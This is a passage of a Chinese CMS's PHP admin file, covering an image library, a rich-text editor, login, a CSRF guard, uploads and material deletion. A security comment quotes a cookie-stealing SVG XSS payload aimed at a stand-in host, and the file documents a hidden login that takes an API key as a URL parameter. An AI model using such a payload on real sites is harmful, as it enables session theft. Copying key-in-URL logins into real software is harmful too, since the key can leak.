        '.dk-mat-empty{grid-column:1/-1;text-align:center;color:#94a3b8;padding:30px;margin:0}',
        '@media(max-width:900px){.dk-mat-grid{grid-template-columns:repeat(4,1fr)}}',
        '@media(max-width:700px){.dk-mat-grid{grid-template-columns:repeat(3,1fr)}}'
      ].join('\n');
      var box=null, curG='all', curPage=1, curQ='', dkMatTarget=null;
      function buildBox(){
        if(box) return box;
        if(!document.getElementById('dkMatCss')){
          var st=document.createElement('style'); st.id='dkMatCss'; st.textContent=DK_MAT_CSS;
          document.head.appendChild(st);
        }
        box=document.createElement('div');
        box.className='dk-mat-modal';
        box.innerHTML='<div class="dk-mat-mask" onclick="dkMatClose()"></div>'
          +'<div class="dk-mat-panel">'
          +'<div class="dk-mat-head"><b>素材库</b><span class="dk-mat-hint" id="dkMatHint">点击图片即插入到正文光标处</span>'
          +'<input type="text" class="dk-mat-search" id="dkMatQ" placeholder="搜索图片名称 / URL…" onkeydown="if(event.keyCode===13){event.preventDefault();dkMatSearch(this.value);}">'
          +'<button type="button" class="dk-mat-go" onclick="dkMatSearch(document.getElementById(\'dkMatQ\').value)">搜索</button>'
          +'<button type="button" class="dk-mat-up" onclick="dkMatUpload()" title="上传本地图片并登记进素材库">⬆ 上传素材</button>'
          +'<button type="button" class="dk-mat-x" onclick="dkMatClose()">✕</button></div>'
          +'<div class="dk-mat-chips" id="dkMatChips"></div>'
          +'<div class="dk-mat-grid" id="dkMatGrid"></div>'
          +'<div class="dk-mat-foot"><span class="dk-mat-info" id="dkMatInfo"></span><span class="dk-mat-pager" id="dkMatPager"></span></div>'
          +'<input type="file" id="dkMatFile" accept="image/*" multiple style="display:none" onchange="dkMatDo(this)">'
          +'</div>';
        document.body.appendChild(box);
        document.getElementById('dkMatGrid').addEventListener('click',function(e){
          var t=e.target.closest ? e.target.closest('.dk-mat-act') : null;
          if(t){
            e.preventDefault(); e.stopPropagation();
            if(t.getAttribute('data-act')==='view'){ dkImgView(t.getAttribute('data-u')); return; }
            if(t.getAttribute('data-act')==='del'){ dkMatDel(parseInt(t.getAttribute('data-i'),10)||0, t.getAttribute('data-u')); return; }
            return;
          }
          var b=e.target.closest('.dk-mat-card');
          if(!b) return;
          var u=b.getAttribute('data-u'); if(u) dkMatInsert(u);
        });
        return box;
      }
      function matchG(m){
        if(curG==='all') return true;
        if(curG===0) return !m.g;
        return m.g===curG;
      }
      function renderChips(){
        var h='<button type="button" class="dk-mat-chip'+(curG==='all'?' on':'')+'" onclick="dkMatFilter(\'all\')">全部（'+DK_MATS.length+'）</button>';
        DK_MAT_GROUPS.forEach(function(g){
          var n=0; DK_MATS.forEach(function(m){ if(m.g===g.id) n++; });
          h+='<button type="button" class="dk-mat-chip'+(curG===g.id?' on':'')+'" onclick="dkMatFilter('+g.id+')">'+dkEsc(g.n)+'（'+n+'）</button>';
        });
        var un=0; DK_MATS.forEach(function(m){ if(!m.g) un++; });
        if(un>0) h+='<button type="button" class="dk-mat-chip'+(curG===0?' on':'')+'" onclick="dkMatFilter(0)">未分组（'+un+'）</button>';
        document.getElementById('dkMatChips').innerHTML=h;
      }
      function renderPager(pages){
        var h='<button type="button" onclick="dkMatPage('+(curPage-1)+')"'+(curPage<=1?' disabled':'')+'>上一页</button>';
        var from=Math.max(1,curPage-2), to=Math.min(pages,from+4);
        from=Math.max(1,to-4);
        if(from>1) h+='<button type="button" onclick="dkMatPage(1)">1</button>'+(from>2?'<span>…</span>':'');
        for(var i=from;i<=to;i++) h+='<button type="button" class="'+(i===curPage?'on':'')+'" onclick="dkMatPage('+i+')">'+i+'</button>';
        if(to<pages) h+=(to<pages-1?'<span>…</span>':'')+'<button type="button" onclick="dkMatPage('+pages+')">'+pages+'</button>';
        h+='<button type="button" onclick="dkMatPage('+(curPage+1)+')"'+(curPage>=pages?' disabled':'')+'>下一页</button>';
        document.getElementById('dkMatPager').innerHTML=h;
      }
      function renderGrid(){
        var list=[]; DK_MATS.forEach(function(m){
          if(!matchG(m)) return;
          if(curQ && (String(m.n)+' '+String(m.u)).toLowerCase().indexOf(curQ)<0) return;
          list.push(m);
        });
        var pages=Math.max(1,Math.ceil(list.length/DK_MAT_PAGE));
        if(curPage>pages) curPage=pages;
        if(curPage<1) curPage=1;
        var start=(curPage-1)*DK_MAT_PAGE;
        var slice=list.slice(start,start+DK_MAT_PAGE);
        var g=document.getElementById('dkMatGrid');
        if(!slice.length){
          g.innerHTML='<p class="dk-mat-empty">'+(curQ?('没有匹配「'+dkEsc(curQ)+'」的素材，换个关键词试试'):'这里还没有素材，可先用右上角「⬆ 上传素材」上传。')+'</p>';
        } else {
          g.innerHTML=slice.map(function(m){
            return '<div class="dk-mat-card" data-u="'+dkEsc(m.u)+'" title="'+dkEsc(m.n)+'">'
              +'<div class="dk-mat-ph"><img src="'+dkEsc(m.u)+'" alt="" loading="lazy"></div>'
              +'<div class="dk-mat-acts">'
              +'<button type="button" class="dk-mat-act" data-act="view" data-u="'+dkEsc(m.u)+'" title="放大查看">🔍</button>'
              +'<button type="button" class="dk-mat-act del" data-act="del" data-i="'+(m.i||0)+'" data-u="'+dkEsc(m.u)+'" title="删除素材">🗑</button>'
              +'</div>'
              +'<div class="dk-mat-nm">'+dkEsc(m.n)+'</div></div>';
          }).join('');
        }
        document.getElementById('dkMatInfo').textContent=list.length
          ? ('共 '+list.length+' 张 · 第 '+curPage+' / '+pages+' 页（每页 '+DK_MAT_PAGE+' 张）')
          : '共 0 张';
        renderPager(pages);
      }
      window.dkMatPick=function(t){
        buildBox(); dkMatTarget=t||null; curG='all'; curQ=''; curPage=1;
        var q=document.getElementById('dkMatQ'); if(q) q.value='';
        document.getElementById('dkMatHint').textContent = dkMatTarget
          ? '点击图片即填入所选字段（图集自动追加一行）'
          : '点击图片即插入到正文光标处';
        renderChips(); renderGrid(); box.classList.add('on');
      };
      window.dkMatClose=function(){ if(box) box.classList.remove('on'); };
      window.dkMatFilter=function(g){ curG=g; curPage=1; renderChips(); renderGrid(); };
      window.dkMatSearch=function(q){ curQ=String(q||'').trim().toLowerCase(); curPage=1; renderGrid(); };
      window.dkMatPage=function(p){ curPage=p; renderGrid(); var g=document.getElementById('dkMatGrid'); if(g) g.scrollTop=0; };
      // ---- 弹窗内删除素材（AJAX，真实删除服务器图片文件；被引用则保留文件）----
      window.dkMatDel=function(i,u){
        if(!confirm('确定删除这张素材？\n将从素材库移除，并真实删除服务器上的图片文件（若图片仍被文章/产品等内容引用，则保留文件以免线上图片失效）。')) return;
        var fd=new FormData(); fd.append('dk_action','del_material'); fd.append('id',i);
        var xhr=new XMLHttpRequest();
        xhr.open('POST','admin.php',true);
        xhr.onload=function(){
          var r=null; try{ r=JSON.parse(xhr.responseText); }catch(e){}
          if(!r||!r.ok){ alert('删除失败，请重试'); return; }
          if(r.inUse){ alert('素材记录已删除；但该图片仍被其它内容引用，已保留服务器文件以免线上图片失效。'); }
          DK_MATS=DK_MATS.filter(function(m){ return i>0 ? (m.i!==i) : (m.u!==u); });
          renderChips(); renderGrid();
        };
        xhr.onerror=function(){ alert('删除失败：网络错误'); };
        xhr.send(fd);
      };
      window.dkMatInsert=function(u){
        if(dkMatTarget){
          var el=document.querySelector(dkMatTarget);
          if(el){
            if(el.tagName==='TEXTAREA'){ var v=String(el.value||'').trim(); el.value=v?v+'\n'+u:u; }
            else { el.value=u; }
            try{ el.dispatchEvent(new Event('input',{bubbles:true})); }catch(e){}
            el.focus();
          }
          dkMatClose(); return;
        }
        insertHtml('<p><img src="'+dkEsc(u)+'" style="max-width:100%;height:auto"></p>'); dkMatClose();
      };
      // ---- 弹窗内直接上传（复用 upload_image 接口，成功后登记进列表并即时显示）----
      window.dkMatUpload=function(){ var f=document.getElementById('dkMatFile'); if(f) f.click(); };
      window.dkMatDo=function(inp){
        var fs=inp.files; if(!fs||!fs.length) return;
        // 快照文件名：onload 里 inp.value='' 会清空 live FileList，届时 fs[i].name 全为 undefined，
        // 导致弹窗内新上传卡片误显示服务器随机文件名（重开才恢复原名）
        var names=[]; for(var ni=0;ni<fs.length;ni++) names.push(String(fs[ni].name||''));
        var fd=new FormData(); fd.append('dk_action','upload_image');
        for(var i=0;i<fs.length;i++) fd.append('files[]',fs[i]);
        var xhr=new XMLHttpRequest();
        xhr.open('POST','admin.php',true);
        xhr.onload=function(){
          inp.value='';
          var r=null; try{ r=JSON.parse(xhr.responseText); }catch(e){}
          if(!r||!r.ok){ alert('上传失败：'+((r&&r.msg)||'服务器返回异常')); return; }
          (r.urls||[]).forEach(function(u,i){
            // 保留原始文件名（与素材库登记一致，去掉扩展名），方便后期按名称搜索
            var n=names[i]?String(names[i]).replace(/\.[^.]+$/,''):'';
            if(!n) n=String(u).split('/').pop()||'素材';
            DK_MATS.unshift({i:((r.ids||[])[i]||0),n:n,u:u,g:(typeof curG==='number'&&curG>0)?curG:0});
          });
          curPage=1; renderChips(); renderGrid();
        };
        xhr.onerror=function(){ inp.value=''; alert('上传失败：网络错误'); };
        xhr.send(fd);
      };
      window.dkToggleHtml=function(){
        var b=document.getElementById('dkHtmlBtn');
        if(ed.getAttribute('contenteditable')==='true'){ src.value=ed.innerHTML; ed.textContent=src.value; ed.setAttribute('contenteditable','false'); ed.classList.add('editor-src'); b.textContent='所见即所得'; }
        else { src.value=ed.textContent; ed.innerHTML=src.value; ed.setAttribute('contenteditable','true'); ed.classList.remove('editor-src'); b.textContent='源码'; }
      };
      window.dkClearEditor=function(){
        if(!confirm('确定清空正文全部内容？')) return;
        if(wang){ wang.clear(); } else { ed.innerHTML=''; }
        src.value=''; if(wang) src.value=wang.getHtml(); ed.focus();
      };
      // ---------- wangEditor V5 初始化（本地静态资源 assets/wangeditor.*，无外部依赖）----------
      if(!window.__wangBooted){
        window.__wangBooted=true;
        function fallbackInit(){ ed.setAttribute('contenteditable','true'); ed.innerHTML=src.value||''; }
        function loadWang(cb){
          if(window.wangEditor){ cb(); return; }
          var l=document.createElement('link'); l.rel='stylesheet'; l.href='assets/wangeditor.css?v='+encodeURIComponent('5.1.23'); document.head.appendChild(l);
          var sc=document.createElement('script');
          sc.src='assets/wangeditor.min.js?v=5.1.23';
          sc.onload=cb;
          sc.onerror=function(){ window.__wangFailed=true; fallbackInit(); alert('wangEditor 加载失败（CDN 不可达），已降级为原生编辑器。'); };
          document.head.appendChild(sc);
        }
        function initWang(){
          var E=window.wangEditor; if(!E||!E.createEditor||!E.createToolbar){ window.__wangFailed=true; fallbackInit(); return; }
          var Boot=E.Boot||E;
          function Btn(fn,title,icon){ this.title=title; this.iconSvg=icon; this.tag='button'; this._fn=fn; }
          Btn.prototype.getValue=function(){ return ''; };
          Btn.prototype.isActive=function(){ return false; };
          Btn.prototype.isDisabled=function(){ return false; };
          Btn.prototype.exec=function(editor){ try{ this._fn(editor); }catch(e){} };
          try{ Boot.registerMenu({ key:'dkMatImage', factory:function(){ var m=new Btn(function(){ window.dkMatPick(); }, '从素材库插入图片', '<svg viewBox="0 0 1024 1024"><path d="M959.877 128l0.123 0.123v767.775l-0.123 0.122H64.102l-0.122-0.122V128.123l0.122-0.123h895.775zM960 64H64C28.795 64 0 92.795 0 128v768c0 35.205 28.795 64 64 64h896c35.205 0 64-28.795 64-64V128c0-35.205-28.795-64-64-64zM832 288.01c0 53.023-42.988 96.01-96.01 96.01s-96.01-42.987-96.01-96.01S682.967 192 735.99 192 832 234.988 832 288.01zM896 832H128V704l224.01-384 256 320h64l224.01-192z"></path></svg>'); return m; } }); }catch(e){}
          try{ Boot.registerMenu({ key:'dkUpload', factory:function(){ var m=new Btn(function(){ window.dkImgUpload(); }, '上传本地图片', '<svg viewBox="0 0 1024 1024"><path d="M512 128c-17.7 0-32 14.3-32 32v320H160c-17.7 0-32 14.3-32 32s14.3 32 32 32h320v320c0 17.7 14.3 32 32 32s32-14.3 32-32V544h320c17.7 0 32-14.3 32-32s-14.3-32-32-32H544V160c0-17.7-14.3-32-32-32z"></path></svg>'); return m; } }); }catch(e){}
          var tb=document.getElementById('dkWangToolbar');
          wang=E.createEditor({
            selector:'#dkEditor',
            html: src.value||'',
            config:{ placeholder:'请输入正文…', onChange:function(editor){ src.value=editor.getHtml(); } }
          });
          E.createToolbar({
            editor: wang,
            selector: tb,
            config:{
              // v2026.10.10：对齐/缩进改为官方 group 下拉；末尾加全屏（toolbar 与 textarea 同父 .field，满足 fullScreen API 前置条件）
              toolbarKeys:['header1','header2','header3','|','bold','italic','color','fontSize','fontFamily','|','bulletedList','numberedList','|','insertLink','dkMatImage','dkUpload','|',
                {key:'group-justify',title:'段落对齐',iconSvg:'<svg viewBox="0 0 1024 1024"><path d="M768 793.6v102.4H51.2v-102.4h716.8z m204.8-230.4v102.4H51.2v-102.4h921.6z m-204.8-230.4v102.4H51.2v-102.4h716.8zM972.8 102.4v102.4H51.2V102.4h921.6z"></path></svg>',menuKeys:['justifyLeft','justifyCenter','justifyRight','justifyJustify']},
                {key:'group-indent',title:'段落缩进',iconSvg:'<svg viewBox="0 0 1024 1024"><path d="M0 64h1024v128H0z m384 192h640v128H384z m0 192h640v128H384z m0 192h640v128H384zM0 832h1024v128H0z m0-128V320l256 192z"></path></svg>',menuKeys:['indent','delIndent']},
                '|','undo','redo','clearStyle','fullScreen']
            }
          });
          // 全屏时右上角常驻「退出全屏」文字按钮 + Esc 快捷退出（wangEditor 全屏非原生 API，Esc 默认无响应）
          try {
            var xf=document.getElementById('dkWangExitFs');
            if(!xf){
              xf=document.createElement('button'); xf.id='dkWangExitFs'; xf.type='button'; xf.textContent='✕ 退出全屏';
              xf.style.cssText='display:none;position:fixed;top:12px;right:16px;z-index:9999;padding:7px 16px;border:none;border-radius:6px;background:rgba(0,0,0,.55);color:#fff;font-size:13px;cursor:pointer';
              xf.onmouseover=function(){ xf.style.background='rgba(0,0,0,.75)'; };
              xf.onmouseout=function(){ xf.style.background='rgba(0,0,0,.55)'; };
              xf.onclick=function(){ try{ wang.unFullScreen(); }catch(e){} };
              document.body.appendChild(xf);
            }
            wang.on('fullScreen',function(){ xf.style.display='block'; });
            wang.on('unFullScreen',function(){ xf.style.display='none'; });
            document.addEventListener('keydown',function(ev){ if(ev.key==='Escape'&&wang&&wang.isFullScreen){ try{ wang.unFullScreen(); }catch(e){} } });
          } catch(eFs) {}
        }
        loadWang(initWang);
      }
    })();
    </script>
    <?php
}

if (isset($_GET['logout'])) {
    $_SESSION = [];
    if (ini_get('session.use_cookies')) {
        $p = session_get_cookie_params();
        setcookie(session_name(), '', time() - 42000, $p['path'], $p['domain'], $p['secure'], $p['httponly']);
    }
    session_destroy();
    header('Location: admin.php'); exit;
}

// ===== 密钥快捷登录（隐藏入口，不在登录表单展示）=====
// 仅供「熟悉 CMS 的内部人员」与「兜客AI 插件一键登录 CMS 后台」使用，客户登录页不出现此入口。
// 用法：admin.php?key=<API_KEY>（GET 或 POST 均可）。该密钥即「我的CMS」对接用的 API Key，
// 与后台「账号 + 密码」相互独立。刻意不写入登录表单，避免对客户暴露。
if (empty($_SESSION['admin'])) {
    $k = trim((string)($_GET['key'] ?? ($_POST['key'] ?? '')));
    if ($k !== '') {
        // v2026.12.14：先校验密钥本身；密钥正确时即使此前被锁也允许登录并清锁。
        // 这样插件偶发旧密钥失败不会把管理员的账号密码登录一起锁死。
        if (admin_key_ok($k)) {
            dk_login_reset('key');
            session_regenerate_id(true); // 登录成功更换会话 ID，防会话固定
            $_SESSION['admin'] = 1;
            $_SESSION['admin_user'] = '密钥登录';
            header('Location: admin.php'); exit;
        } elseif (dk_login_locked('key')) {
            $loginErr = '尝试过于频繁，请 15 分钟后再试';
        } else {
            dk_login_fail('key', 5);
        }
    }
}

$loginErr = $loginErr ?? '';
if (isset($_POST['do_login'])) {
    $u = trim((string)($_POST['user'] ?? ''));
    $p = (string)($_POST['pass'] ?? '');
    // v2026.12.14：先验密码。密码正确时即便被频控锁住也放行并清锁，
    // 避免高防共享 IP 下被别的失败请求连累；数据库异常不再误报「账号或密码不正确」。
    $ok = admin_login_ok($u, $p);
    $dbErr = (string)($GLOBALS['admin_login_db_error'] ?? '');
    if ($ok) {
        dk_login_reset('pw');
        session_regenerate_id(true);
        $_SESSION['admin'] = 1;
        $_SESSION['admin_user'] = $u;
        header('Location: admin.php'); exit;
    } elseif ($dbErr !== '') {
        $loginErr = '数据库暂时不可用，请稍后重试';
    } elseif (dk_login_locked('pw')) {
        $loginErr = '尝试过于频繁，请 15 分钟后再试';
    } else {
        dk_login_fail('pw');
        $loginErr = '账号或密码不正确';
    }
}

if (empty($_SESSION['admin'])) {
    ?><!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>登录 · 兜客AI CMS</title><?php if (cms_favicon() !== ''): ?><link rel="icon" href="<?php echo h(cms_favicon()); ?>" type="image/x-icon"><?php endif; ?><link rel="stylesheet" href="assets/admin.css?v=<?php echo @filemtime(__DIR__ . '/assets/admin.css'); ?>"></head>
<body>
<div class="login-wrap">
  <style>
  .login-pw{position:relative}
  .login-pw input{padding-right:46px}
  .login-eye{position:absolute;right:6px;top:50%;transform:translateY(-50%);width:34px;height:32px;border:0;background:transparent;cursor:pointer;color:#64748b;line-height:0;border-radius:5px;display:flex;align-items:center;justify-content:center;padding:0}
  .login-eye:hover{background:#f1f5f9;color:#1d4ed8}
  .login-eye svg{width:16px;height:16px;display:block}
  </style>
  <form class="login-card" method="post">
    <div class="login-logo"><div class="logo">兜</div><b>兜客AI CMS</b></div>
    <h2>内容管理系统 · 后台登录</h2>
    <label>管理员账号</label>
    <input type="text" name="user" placeholder="请输入管理员账号（手机号）" inputmode="numeric" autofocus required>
    <label>登录密码</label>
    <div class="login-pw">
      <input type="password" name="pass" id="dkLoginPass" placeholder="请输入登录密码" required>
      <button type="button" class="login-eye" id="dkLoginEye" aria-label="显示密码" title="显示/隐藏密码"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M2 12s3.6-6 10-6 10 6 10 6-3.6 6-10 6-10-6-10-6Z"/><circle cx="12" cy="12" r="2.6"/></svg></button>
    </div>
    <button class="btn btn-primary" name="do_login" value="1">进 入 后 台</button>
    <?php if ($loginErr): ?><div class="login-err"><?php echo h($loginErr); ?></div><?php endif; ?>
    <div class="login-author">作者：<a href="https://www.vdouk.cn/" target="_blank" rel="noopener">兜客AI · 自动化内容运营平台 ↗</a></div>
  </form>
  <script>
  (function(){
    var i=document.getElementById('dkLoginPass'), b=document.getElementById('dkLoginEye');
    if(!i||!b)return;
    var eyeOpen='<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M2 12s3.6-6 10-6 10 6 10 6-3.6 6-10 6-10-6-10-6Z"/><circle cx="12" cy="12" r="2.6"/></svg>';
    var eyeOff='<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M2 12s3.6-6 10-6c1.7 0 3.2.5 4.5 1.2M22 12s-3.6 6-10 6c-1.7 0-3.2-.5-4.5-1.2"/><path d="M9.9 5.3A10.6 10.6 0 0 1 12 5c6.4 0 10 7 10 7a17.6 17.6 0 0 1-2.2 3M6.2 7.3A17.9 17.9 0 0 0 2 12s3.6 6 10 6a10.7 10.7 0 0 0 2.4-.3"/><path d="M3 3l18 18"/></svg>';
    b.addEventListener('click',function(){
      var show=i.type==='password';
      i.type=show?'text':'password';
      b.innerHTML=show?eyeOff:eyeOpen;
      b.setAttribute('aria-label',show?'隐藏密码':'显示密码');
      i.focus();
    });
  })();
  </script>
</div></body></html><?php
    exit;
}

// ===== CSRF 全局守卫（v2026.09.19）=====
// 后台所有写操作都必须通过校验：带 token 或来自本站；否则 403。
// 这样即便管理员在其它标签页打开恶意页面，也无法静默触发删除/清理类操作。
$dkWriteKeys = [
    'del_article', 'pin_article', 'toggle_art', 'del_site', 'cleanup_dup', 'cleanup_names', 'del_matg', 'del_mat',
    'clear_crawlers', 'cleanup_bots', 'del_friend', 'del_cat', 'del_link', 'del_lead', 'del_complaint',
    'handle_complaint', 'wh_del', 'wh_test', 'push_home',
];
// v5.28.77 安全加固：白名单是"黑名单式"防御——日后有人加一个 admin.php?foo=1 的GET 写操作
// 而忘了登记进 $dkWriteKeys，就会**静默失去 CSRF 保护**。这里补一层兜底：
// GET 参数名命中"写操作动词"（del_/save/clear/toggle…）却不在白名单里 → 同样要求 token。
$dkSuspiciousGet = false;
foreach ($_GET as $dkGk => $dkGv) {
    if (in_array($dkGk, $dkWriteKeys, true)) continue;          // 已登记，走下面的常规判定
    if (preg_match('/^(del_|delete|save|add|edit|update|clear|cleanup|toggle|pin|handle_|set_|reset|import|upload|regen|create|remove)/i', (string)$dkGk)) {
        $dkSuspiciousGet = true; break;
    }
}
$dkIsWrite = false;
foreach ($dkWriteKeys as $wk) { if (isset($_GET[$wk]) || isset($_POST[$wk])) { $dkIsWrite = true; break; } }
$isPost = (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'POST');
// 登录请求还没有会话 token，跳过；其余 POST 与所有写操作都要校验
if ($dkIsWrite || $dkSuspiciousGet || ($isPost && !isset($_POST['do_login']))) {
    csrf_check();
}

// ---------------- AJAX：站点搜索（v2026.09.19）----------------
// 站点数上千时，直接把全部站点渲染进 <select> 会让编辑页体积暴涨（百 KB 级）。
// 改为按关键词实时搜索，返回前 50 条，页面只保留「全部站点 + 当前站点」。
if (isset($_GET['ajax']) && $_GET['ajax'] === 'sites') {
    header('Content-Type: application/json; charset=utf-8');
    $kw = trim((string)($_GET['q'] ?? ''));
    $out = [];
    try {
        if ($kw === '') {
            $rows = $pdo->query('SELECT id,name,level FROM sites ORDER BY id LIMIT 50')->fetchAll();
        } else {
            $like = '%' . $kw . '%';
            $st = $pdo->prepare('SELECT id,name,level FROM sites WHERE name LIKE ? OR slug LIKE ? OR id=? ORDER BY id LIMIT 50');
            $st->execute([$like, $like, intval($kw)]);
            $rows = $st->fetchAll();
        }
        foreach ($rows as $r) $out[] = ['id' => intval($r['id']), 'name' => (string)$r['name'], 'level' => (string)$r['level']];
    } catch (Exception $e) {}
    echo json_encode($out, JSON_UNESCAPED_UNICODE);
    exit;
}

// AJAX：全量站点精简列表（供「一键转拼音路径名」按需拉取；站点页不再内联整份 JSON，页面体积从 ~200KB 降到 ~34KB）
if (isset($_GET['ajax']) && $_GET['ajax'] === 'sites_all') {
    header('Content-Type: application/json; charset=utf-8');
    $out = [];
    try {
        foreach ($pdo->query('SELECT id,name,level FROM sites ORDER BY id')->fetchAll() as $r) {
            $out[] = ['id' => intval($r['id']), 'name' => (string)$r['name'], 'level' => (string)$r['level']];
        }
    } catch (Exception $e) {}
    echo json_encode($out, JSON_UNESCAPED_UNICODE);
    exit;
}

// ---------------- 编辑器：AJAX 上传本地图片（返回 JSON，供富文本编辑器插入正文）----------------
if (isset($_POST['dk_action']) && $_POST['dk_action'] === 'upload_image') {
    header('Content-Type: application/json; charset=utf-8');
    $out = ['ok' => 0, 'urls' => [], 'msg' => ''];
    $dir = __DIR__ . '/uploads';
    if (!is_dir($dir)) @mkdir($dir, 0755, true);
    // v5.28.77 安全加固：① **移除 svg**——SVG 以 image/svg+xml 从**同源** /uploads/xxx.svg 直接回显，
    //   `<svg onload="fetch('//evil/'+document.cookie)">` 会执行JS，可窃取管理员 PHPSESSID 与 CSRF token
    //   （存储型 XSS 直打后台）；② 补真实图片校验（原来只看扩展名，改名伪装即可绕过）；
    //   ③ 补单文件体积上限（原来无限制，可批量传超大文件打满磁盘）。
    $allow = ['jpg', 'jpeg', 'png', 'gif', 'webp', 'bmp'];
    $allowMime = ['image/jpeg', 'image/png', 'image/gif', 'image/webp', 'image/bmp', 'image/x-ms-bmp'];
    $dkMaxBytes = 8 * 1024 * 1024;   // 单张上限 8MB
    $dkImgOk = function ($tmp) use ($allowMime, $dkMaxBytes) {
        try {
            if (!is_file($tmp) || filesize($tmp) > $dkMaxBytes) return false;
            $fi = @getimagesize($tmp);          // 不是真图片直接 false（挡掉伪装成图片的脚本）
            if ($fi === false) return false;
            $mime = isset($fi['mime']) ? strtolower($fi['mime']) : '';
            return in_array($mime, $allowMime, true);
        } catch (Exception $e) { return false; }
    };
    $ins = $pdo->prepare('INSERT INTO materials (group_id,name,url,source) VALUES (?,?,?,?)');
    if (!empty($_FILES['files']) && is_array($_FILES['files']['name'])) {
        $n = count($_FILES['files']['name']);
        for ($i = 0; $i < $n; $i++) {
            if (($_FILES['files']['error'][$i] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_OK) continue;
            $tmp = $_FILES['files']['tmp_name'][$i];
            $orig = (string)$_FILES['files']['name'][$i];
            $ext = strtolower(pathinfo($orig, PATHINFO_EXTENSION));
            if (!in_array($ext, $allow, true) || !@is_uploaded_file($tmp) || !$dkImgOk($tmp)) continue;
            $base = 'mat_' . date('YmdHis') . '_' . substr(md5($orig . microtime() . mt_rand()), 0, 8) . '.' . $ext;
            if (!@move_uploaded_file($tmp, $dir . '/' . $base)) continue;
            $url = rtrim(cms_config_base_url(), '/') . '/uploads/' . $base;
            // 同时登记进素材库（未分组），便于以后在「素材库」里复用
            $mid = 0;
            try { $ins->execute([0, mb_substr(pathinfo($orig, PATHINFO_FILENAME), 0, 200), $url, 'cms']); $mid = intval($pdo->lastInsertId()); } catch (Exception $e) {}
            $out['urls'][] = $url;
            $out['ids'][] = $mid;
        }
    }
    if ($out['urls']) {
        $out['ok'] = 1;
    } else {
        $out['msg'] = '没有可用的图片（请选择 jpg/png/gif/webp 等；单张不能超过服务器 upload_max_filesize 限制）';
    }
    echo json_encode($out);
    exit;
}
// ---- 素材库弹窗：AJAX 删除素材（删除素材登记记录 + 真实删除服务器上的图片文件）----
// 把素材 url（可能是带域名的完整地址）解析为 uploads/ 下的真实文件路径；
//   仅允许删除 uploads 目录内的文件，含防目录穿越；无法解析（如外链图片）返回 null。
function dk_material_filepath($url) {
    $dir = realpath(__DIR__ . '/uploads');
    if (!$dir) return null;
    $u = (string)$url;
    $u = preg_replace('#^(https?:)?//[^/]+#i', '', $u);   // 去掉 协议+域名，保留 /uploads/...
    $u = ltrim($u, '/');                                    // -> uploads/xxx.jpg
    if ($u === '' || strpos($u, '..') !== false) return null;
    if (stripos($u, 'uploads/') !== 0) return null;         // 只允许 uploads 目录树
    $p = realpath($dir . '/' . substr($u, strlen('uploads/')));
    if (!$p) return null;
    if (strpos($p, $dir . DIRECTORY_SEPARATOR) !== 0) return null;
    return is_file($p) ? $p : null;
}
// 该素材图片是否仍被其它地方引用（文章/产品/单页/问答 内容或封面，或其它素材登记复用）
function dk_material_in_use($pdo, $url, $exceptId) {
    $like = '%' . str_replace(['%', '_'], ['\\%', '\\_'], (string)$url) . '%';
    $scan = [
        'articles' => ['content'],
        'products' => ['content', 'images', 'cover'],
        'pages'    => ['content'],
        'faqs'     => ['answer', 'cover'],
    ];
    foreach ($scan as $t => $fs) {
        foreach ($fs as $f) {
            try {
                $st = $pdo->prepare("SELECT 1 FROM `$t` WHERE `$f` LIKE ? LIMIT 1");
                $st->execute([$like]);
                if ($st->fetchColumn()) return true;
            } catch (Exception $e) {}
        }
    }
    try {
        $st = $pdo->prepare('SELECT COUNT(*) FROM materials WHERE url=? AND id<>?');
        $st->execute([(string)$url, intval($exceptId)]);
        if ($st->fetchColumn() > 0) return true;
    } catch (Exception $e) {}
    return false;
}
// 统一删除素材：删记录 +（无其它引用时）删服务器物理文件。返回删除明细。
function dk_delete_material($pdo, $id) {
    $id = intval($id);
    $res = ['ok' => false, 'file' => false, 'inUse' => false];
    if ($id <= 0) return $res;
    $st = $pdo->prepare('SELECT url FROM materials WHERE id=?');
    $st->execute([$id]);
    $url = $st->fetchColumn();
    if ($url === false) return $res;
    $res['ok'] = true;
    $path = dk_material_filepath($url);
    if ($path && dk_material_in_use($pdo, $url, $id)) {
        $res['inUse'] = true;
    } elseif ($path) {
        if (@unlink($path)) $res['file'] = true;
    }
    $pdo->prepare('DELETE FROM materials WHERE id=?')->execute([$id]);
    return $res;
}
function dk_material_duplicates($pdo, $gid) {
    $sql = 'SELECT * FROM materials';
    $args = [];
    if ($gid > 0) { $sql .= ' WHERE group_id=?'; $args[] = $gid; }
    elseif ($gid === -1) { $sql .= ' WHERE group_id=0'; }
    $st = $pdo->prepare($sql . ' ORDER BY id DESC');
    $st->execute($args);
    $map = [];
    foreach ($st->fetchAll() as $row) {
        $k = dk_mat_url_key($row['url'] ?? '');
        if ($k === '') continue;
        $map[intval($row['group_id']) . '|' . $k][] = $row;
    }
    foreach ($map as $k => $arr) { if (count($arr) < 2) unset($map[$k]); }
    return $map;
}
if (isset($_POST['dk_action']) && $_POST['dk_action'] === 'del_material') {
    header('Content-Type: application/json; charset=utf-8');
    $mid = intval($_POST['id'] ?? 0);
    $r = ($mid > 0) ? dk_delete_material($pdo, $mid) : ['ok' => false, 'file' => false, 'inUse' => false];
    echo json_encode(['ok' => $r['ok'] ? 1 : 0, 'fileDeleted' => $r['file'] ? 1 : 0, 'inUse' => $r['inUse'] ? 1 : 0]);
    exit;
}

// ---------------- 数据操作 ----------------
// 内容类型 → 保存后回跳的管理列表页
function dk_type_page($type) {
    $map = ['product' => 'products', 'faq' => 'faqs', 'page' => 'pages'];
    return $map[$type] ?? 'articles';
}
if (isset($_POST['save_article'])) {
    $id = intval($_POST['id'] ?? 0);
    $siteId = intval($_POST['site_id'] ?? 1);
    $categoryId = intval($_POST['category_id'] ?? 0);
    $title = trim($_POST['title'] ?? '');
    $content = $_POST['content'] ?? '';
    $summary = $_POST['summary'] ?? '';
    $cover = $_POST['cover'] ?? '';
